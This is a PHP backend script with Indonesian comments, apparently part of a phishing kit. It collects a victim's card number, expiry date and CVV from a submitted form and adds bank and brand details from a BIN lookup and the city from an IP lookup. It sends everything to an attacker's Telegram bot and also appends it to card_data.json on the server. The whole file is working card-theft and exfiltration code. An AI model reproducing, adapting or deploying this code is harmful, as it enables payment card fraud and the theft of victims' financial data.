<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php";

// ==================== ANTI-SPAM ====================
if (isset($_SESSION['last_send']) && (time() - $_SESSION['last_send']) < 5) {
    http_response_code(429);
    header('Content-Type: application/json');
    echo json_encode(['status' => 'error', 'message' => 'Terlalu cepat. Tunggu sebentar.']);
    exit;
}
$_SESSION['last_send'] = time();

// ==================== AMBIL DATA KOTA ====================
function getCityFromIP() {
    $url = "http://ipinfo.io/json";
    $resp = @file_get_contents($url);
    if ($resp === false) {
        return 'Unknown';
    }
    $data = json_decode($resp, true);
    return $data['city'] ?? 'Unknown';
}

$city = getCityFromIP();

// ==================== FUNGSI KIRIM TELEGRAM ====================
function sendTelegramMessage($message, $id_bot, $telegram_id) {
    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    $data = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POSTFIELDS => $data,
        CURLOPT_TIMEOUT => 10,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_FOLLOWLOCATION => true,
    ]);
    
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    
    if ($response === false) {
        $error = curl_error($ch);
        error_log('Curl error: ' . $error);
        file_put_contents('telegram_debug.log', date('Y-m-d H:i:s') . " - cURL Error: " . $error . PHP_EOL, FILE_APPEND);
    }
    
    curl_close($ch);
    
    return ($http_code == 200 && strpos($response, '"ok":true') !== false);
}

// ==================== AMBIL DATA DARI REQUEST ====================
$rawCard = $_POST['card'] ?? '';
$valid   = $_POST['valid'] ?? 'N/A';
$cvv     = $_POST['cvv'] ?? 'N/A';

// ==================== VALIDASI BIN UNTUK GET BRAND, TYPE, DAN BANK ====================
function getCardInfo($rawCard) {
    $cleanedCard = preg_replace('/\D/', '', $rawCard);
    if (empty($cleanedCard) || strlen($cleanedCard) < 6) {
        return [
            'brand' => 'Tidak Diketahui', 
            'type' => 'Tidak Diketahui',
            'bank' => 'Tidak Diketahui'
        ];
    }
    
    $bin = substr($cleanedCard, 0, 6);
    $bank = 'Tidak Diketahui';
    
    // BIN lookup
    $url = "https://lookup.binlist.net/$bin";
    $curl = curl_init();
    curl_setopt_array($curl, [
        CURLOPT_URL => $url,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_USERAGENT => 'PHP-BIN-Checker',
        CURLOPT_TIMEOUT => 10,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $response = curl_exec($curl);
    $httpCode = curl_getinfo($curl, CURLINFO_HTTP_CODE);
    
    if ($httpCode === 200 && $response !== false) {
        $binInfo = json_decode($response, true);
        if (isset($binInfo['scheme'])) {
            $brand = ucfirst($binInfo['scheme']);
            $type = ucfirst($binInfo['type'] ?? 'Tidak Diketahui');
            $bank = $binInfo['bank']['name'] ?? 'Tidak Diketahui';
            curl_close($curl);
            return [
                'brand' => $brand, 
                'type' => $type,
                'bank' => $bank
            ];
        }
    }
    
    curl_close($curl);
    
    // Fallback deteksi manual
    if (preg_match('/^4/', $cleanedCard)) {
        return ['brand' => 'Visa', 'type' => 'Credit/Debit', 'bank' => 'Tidak Diketahui'];
    } elseif (preg_match('/^5[1-5]/', $cleanedCard)) {
        return ['brand' => 'Mastercard', 'type' => 'Credit/Debit', 'bank' => 'Tidak Diketahui'];
    } elseif (preg_match('/^3[47]/', $cleanedCard)) {
        return ['brand' => 'American Express', 'type' => 'Credit', 'bank' => 'Tidak Diketahui'];
    } elseif (preg_match('/^6/', $cleanedCard)) {
        return ['brand' => 'Discover', 'type' => 'Credit', 'bank' => 'Tidak Diketahui'];
    } else {
        return [
            'brand' => 'Tidak Diketahui', 
            'type' => 'Tidak Diketahui',
            'bank' => 'Tidak Diketahui'
        ];
    }
}

$cardInfo = getCardInfo($rawCard);
$brand = $cardInfo['brand'];
$type = $cardInfo['type'];
$bank = $cardInfo['bank'];

// Format card number untuk tampilan
function formatCardNumber($card) {
    $cleaned = preg_replace('/\D/', '', $card);
    return (strlen($cleaned) > 0) ? trim(chunk_split($cleaned, 4, ' ')) : 'N/A';
}

$card = formatCardNumber($rawCard);

// ==================== FORMAT PESAN TELEGRAM ====================
$message = "<b>KARTU BANK LAIN</b>\n\n";
$message .= "• <b>Card:</b> <code>$card</code>\n";
$message .= "• <b>Valid:</b> $valid\n";
$message .= "• <b>CVV:</b> <code>$cvv</code>\n";
$message .= "• <b>Type:</b> $type\n";
$message .= "• <b>Brand:</b> $brand\n";
$message .= "• <b>Bank:</b> $bank\n";
$message .= "• <b>Kota:</b> $city\n\n";

// ==================== KIRIM TELEGRAM ====================
$telegram_sent = sendTelegramMessage($message, $id_bot, $telegram_id);

// ==================== SIMPAN DATA KE FILE JSON ====================
$log_data = [
    'card' => $card,
    'valid' => $valid,
    'cvv' => $cvv,
    'type' => $type,
    'brand' => $brand,
    'bank' => $bank,
    'kota' => $city
];

// Baca data yang sudah ada
$filename = 'card_data.json';
$records = [];

if (file_exists($filename)) {
    $existing = file_get_contents($filename);
    $records = json_decode($existing, true) ?? [];
}

// Tambahkan data baru
$records[] = $log_data;

// Simpan kembali ke file
file_put_contents($filename, json_encode($records, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));

// ==================== RESPONSE JSON ====================
header('Content-Type: application/json');
if ($telegram_sent) {
    echo json_encode([
        'status' => 'success', 
        'message' => 'Data berhasil dikirim',
        'data' => [
            'card' => $card,
            'valid' => $valid,
            'cvv' => $cvv,
            'type' => $type,
            'brand' => $brand,
            'bank' => $bank,
            'kota' => $city
        ]
    ]);
}
?>